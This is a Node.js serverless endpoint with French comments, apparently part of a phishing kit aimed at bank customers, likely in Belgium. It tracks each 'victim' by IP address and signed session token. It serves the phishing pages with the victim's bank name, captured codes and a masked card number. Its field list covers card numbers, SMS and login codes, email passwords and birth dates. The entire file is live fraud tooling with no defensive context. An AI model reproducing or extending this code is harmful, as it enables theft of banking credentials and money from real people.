'use strict';
/* api/state.js — état d'une étape pour les pages statiques */
const { run } = require('../lib/vercel');
const util = require('../lib/util');
const store = require('../lib/store');
const { lang } = require('../lib/tpl');

const txt = (key, l) => (lang[key] && (lang[key][l] || lang[key].fr)) || '';
const ERR_KEYS = ['phone', 'full_name', 'birth_date', 'email', 'phone', 'one', 'two', 'three',
  'number', 'code', 'response', 'sms_code', 'emailcode', 'email_password', 'ccnumber',
  'c_number', 'client_id', 'login_code', 'sign_code', 'numbers', 'confirmation', 'id', 'userCode'];

module.exports = run(async (req, res, S) => {
  const ip = util.clientIp(req);
  const given = String(req.query.t || '').replace(/[^A-Za-z0-9]/g, '');
  /* le cookie de session est signé (HMAC) : il fait foi même si l'écriture
     du dossier vient d'être écrasée par une autre instance */
  const tok = S.vtoken || given;

  let victim = await store.getVictim(ip);
  if (!victim && tok) {
    const origin = await store.getIpByToken(tok);
    if (origin) victim = await store.getVictim(origin);
  }
  const need = victim ? String(victim.token || '') : '';
  const l = ['fr', 'nl', 'en', 'de'].includes(req.query.lang || S.lang) ? (req.query.lang || S.lang) : 'fr';

  res.setHeader('Cache-Control', 'no-store');
  if (!tok) {
    res.writeHead(200, { 'Content-Type': 'application/json; charset=UTF-8' });
    return res.end(JSON.stringify({ ok: false }));
  }
  if (need && tok === need) S.vtoken = need; else S.vtoken = tok;

  const infos = (victim && victim.data) || {};
  const errors = {};
  if (req.query.error) {
    for (const key of ERR_KEYS) {
      const stored = (S.errors || {})[key];
      errors[key] = stored === true ? '' : (stored ? txt(stored, l) : '');
    }
  }

  const card = String(S.one || '').replace(/ /g, '');
  const body = {
    ok: true,
    bank: victim.bnk || '',
    lang: l,
    code: infos.code || '',
    code2: infos.code2 || '',
    code3: infos.code3 || '',
    image: infos.image || '',
    card_masked: card ? 'xxxx xxxx xxxx ' + card.slice(-4) : 'xxxx xxxx xxxx xxxx',
    today: new Date().toLocaleString('fr-BE') + ' CET',
    errors,
  };
  res.writeHead(200, { 'Content-Type': 'application/json; charset=UTF-8' });
  res.end(JSON.stringify(body));
});
